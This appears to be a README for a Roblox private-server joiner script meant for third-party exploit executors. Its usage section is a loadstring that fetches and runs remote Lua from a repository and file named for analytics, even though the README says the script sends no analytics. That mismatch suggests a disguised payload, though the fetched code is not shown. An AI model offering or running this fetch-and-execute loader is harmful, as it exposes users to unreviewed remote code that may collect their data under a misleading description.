# Isnow Roblox Private-Server Joiner

This repository contains a Roblox Lua script that resolves the configured Roblox server-share code and teleports the local player directly into the returned private server.

The script resolves this share code:

```text
bd2c4adc9904a649837f7d1e197abff7
```

It sends the code to Roblox's share-link resolver, reads `placeId` and `privateServerId`, and calls `TeleportService:TeleportToPlaceInstance`. It does not open a browser, copy the link, send analytics, or use the old website.

The executor must provide one of these HTTP request functions: `request`, `http_request`, `syn.request`, or `fluxus.request`.

## Loadstring

```lua
loadstring(game:HttpGet(
    "https://raw.githubusercontent.com/IsnowDev7/IsnowScriptAnalytics/main/roblox-analytics.lua"
))()
```
